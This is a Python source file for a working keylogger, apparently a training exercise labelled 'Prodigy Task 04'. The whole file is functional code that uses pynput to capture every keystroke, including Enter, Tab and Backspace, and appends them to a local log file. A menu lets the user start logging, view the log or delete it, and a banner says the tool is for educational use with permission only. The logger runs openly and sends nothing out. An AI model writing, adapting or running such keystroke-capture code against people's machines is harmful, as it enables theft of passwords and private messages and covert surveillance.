import os
import sys
import signal
import datetime
from pynput import keyboard

LOG_FILE = "keylog.txt"
_pressed_keys = []
_listener = None

def get_log_path():
    """Log file goes in the same directory as this script."""
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), LOG_FILE)

def write_log(data):
    path = get_log_path()
    with open(path, 'a', encoding='utf-8') as f:
        f.write(data)

def on_press(key):
    timestamp = datetime.datetime.now().strftime("%H:%M:%S")
    try:
        char = key.char
        entry = char if char else ''
    except AttributeError:
        # special keys
        name = str(key).replace('Key.', '')
        if name == 'space':
            entry = ' '
        elif name == 'enter':
            entry = '\n'
        elif name == 'backspace':
            entry = '[BS]'
        elif name == 'tab':
            entry = '\t'
        else:
            entry = f'[{name}]'

    if entry:
        _pressed_keys.append(entry)
        # flush to file every 10 keypresses to avoid data loss on crash
        if len(_pressed_keys) >= 10:
            flush_buffer()

def flush_buffer():
    if _pressed_keys:
        write_log(''.join(_pressed_keys))
        _pressed_keys.clear()

def on_release(key):
    # stop on Escape — useful during testing
    if key == keyboard.Key.esc:
        flush_buffer()
        stamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        write_log(f'\n\n--- Session ended at {stamp} ---\n')
        print("\n[*] ESC pressed — stopping logger.")
        return False

def start_logging():
    global _listener
    stamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    write_log(f'\n\n=== Session started at {stamp} ===\n')

    print(f"[*] Keylogger running. Logging to: {get_log_path()}")
    print("[*] Press ESC to stop.\n")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as _listener:
        _listener.join()

    flush_buffer()

def view_log():
    path = get_log_path()
    if not os.path.isfile(path):
        print("  No log file found yet.")
        return
    print(f"\n--- Contents of {LOG_FILE} ---\n")
    with open(path, 'r', encoding='utf-8') as f:
        print(f.read())
    print("--- End of log ---\n")

def clear_log():
    path = get_log_path()
    if os.path.isfile(path):
        os.remove(path)
        print(f"  Log file deleted: {path}")
    else:
        print("  No log file to delete.")

def signal_handler(sig, frame):
    flush_buffer()
    print("\n[*] Interrupted — flushing buffer and exiting.")
    sys.exit(0)

def main():
    signal.signal(signal.SIGINT, signal_handler)

    print("=" * 50)
    print("      Simple Keylogger — Prodigy Task 04")
    print("=" * 50)
    print("\n  ⚠  For educational use only. Only run on")
    print("     systems you own or have permission for.")

    while True:
        print("\nOptions:")
        print("  1. Start logging keystrokes")
        print("  2. View log file")
        print("  3. Clear log file")
        print("  4. Exit")

        choice = input("\nChoose (1-4): ").strip()

        if choice == '1':
            start_logging()
        elif choice == '2':
            view_log()
        elif choice == '3':
            confirm = input("  Delete log file? (y/n): ").strip().lower()
            if confirm == 'y':
                clear_log()
        elif choice == '4':
            print("\nBye!\n")
            break
        else:
            print("  Invalid option.")

if __name__ == "__main__":
    main()
